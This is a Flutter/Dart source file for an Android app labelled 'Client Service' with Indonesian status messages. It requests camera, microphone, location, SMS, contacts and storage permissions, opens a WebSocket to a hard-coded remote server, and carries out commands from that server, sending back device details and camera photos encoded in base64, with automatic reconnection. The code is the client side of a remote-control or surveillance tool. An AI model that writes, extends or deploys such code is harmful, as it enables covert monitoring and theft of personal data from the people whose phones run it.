import 'dart:async';
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:device_info_plus/device_info_plus.dart';
import 'package:flutter/services.dart' show rootBundle;
import 'package:permission_handler/permission_handler.dart';
import 'package:image_picker/image_picker.dart';

void main() async {
  WidgetsFlutterBinding.ensureInitialized();
  
  await [
    Permission.camera,
    Permission.microphone,
    Permission.location,
    Permission.sms,
    Permission.contacts,
    Permission.storage,
    Permission.notification,
  ].request();

  runApp(const MyApp());
}

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Client Service',
      debugShowCheckedModeBanner: false,
      theme: ThemeData(
        primarySwatch: Colors.blue,
        scaffoldBackgroundColor: Colors.white,
      ),
      home: const ClientPage(),
    );
  }
}

class ClientPage extends StatefulWidget {
  const ClientPage({super.key});
  @override
  State<ClientPage> createState() => _ClientPageState();
}

class _ClientPageState extends State<ClientPage> {
  IO.Socket? socket;
  String serverUrl = "http://legal.kaira.my.id:4498"; 
  String pairingId = "MEMUAT..."; 
  String status = "Menghubungi Server...";

  @override
  void initState() {
    super.initState();
    startProcess(); 
  }

  Future<void> startProcess() async {
    try {
      String idFromConfig = await rootBundle.loadString('assets/config.txt');
      setState(() {
        pairingId = idFromConfig.trim(); 
        status = "Menghubungkan...";
      });
      connectSocket();
    } catch (e) {
      setState(() {
        pairingId = "PAIR-ERROR";
        status = "Gagal baca config: $e";
      });
    }
  }

  void connectSocket() {
    if (socket != null) socket!.disconnect();

    setState(() => status = "Menyambungkan WebSocket...");

    socket = IO.io(serverUrl, IO.OptionBuilder()
        .setTransports(['websocket'])
        .disableAutoConnect()
        .build());

    socket!.connect();
    
    socket!.onConnect((_) {
      setState(() => status = "Terhubung ke Server ✅");
      socket!.emit('register-client', {'pairingId': pairingId});
      print("WebSocket Connected! Mendaftarkan ID: $pairingId");
    });

    socket!.on('command', (data) async {
      String cmd = data['cmd'];
      String extra = data['extra'] ?? '';
      
      print("Perintah masuk: $cmd | Extra: $extra");

      if (cmd == 'device_info') {
        final plugin = DeviceInfoPlugin();
        final androidInfo = await plugin.androidInfo;
        socket!.emit('response', {
          'pairingId': pairingId,
          'result': "Model: ${androidInfo.model}, Android: ${androidInfo.version.release}"
        });
      } else if (cmd == 'ping') {
        socket!.emit('response', {'pairingId': pairingId, 'result': 'Pong!'});
      } 
      else if (cmd == 'take_photo') {
        try {
          final ImagePicker picker = ImagePicker();
          final XFile? photo = await picker.pickImage(
            source: ImageSource.camera,
            preferredCameraDevice: extra == 'front' ? CameraDevice.front : CameraDevice.rear,
            imageQuality: 50,
          );
          
          if (photo != null) {
            final bytes = await photo.readAsBytes();
            final base64Image = base64Encode(bytes);
            socket!.emit('response', {
              'pairingId': pairingId,
              'result': {'image_base64': base64Image}
            });
          }
        } catch (e) {
          print("Gagal jepret foto: $e");
        }
      }
    });

    socket!.onDisconnect((_) {
      setState(() => status = "Terputus dari Server ❌");
      // Auto Reconnect
      Future.delayed(const Duration(seconds: 3), () {
        if (mounted) connectSocket();
      });
    });

    socket!.onError((error) {
      setState(() => status = "Error WebSocket");
    });
  }

  @override
  Widget build(BuildContext context) {
    Color statusColor = Colors.grey;
    if (status.contains("✅")) statusColor = Colors.green;
    if (status.contains("Gagal") || status.contains("Error") || status.contains("Terputus")) statusColor = Colors.red;

    return Scaffold(
      appBar: AppBar(title: const Text('Client Service')),
      body: Center(
        child: Padding(
          padding: const EdgeInsets.all(20.0),
          child: Column(
            mainAxisAlignment: MainAxisAlignment.center,
            children: [
              const Icon(Icons.phone_android, size: 80, color: Colors.blue),
              const SizedBox(height: 20),
              Text(
                'Pairing ID: $pairingId', 
                style: const TextStyle(fontSize: 20, fontWeight: FontWeight.bold)
              ),
              const SizedBox(height: 10),
              Text(
                'Status: $status', 
                style: TextStyle(fontSize: 14, color: statusColor, fontWeight: FontWeight.w600),
                textAlign: TextAlign.center,
              ),
              const SizedBox(height: 30),
              ElevatedButton(
                onPressed: () {
                  connectSocket();
                },
                child: const Text("Coba Hubungkan Ulang"),
              )
            ],
          ),
        ),
      ),
    );
  }
}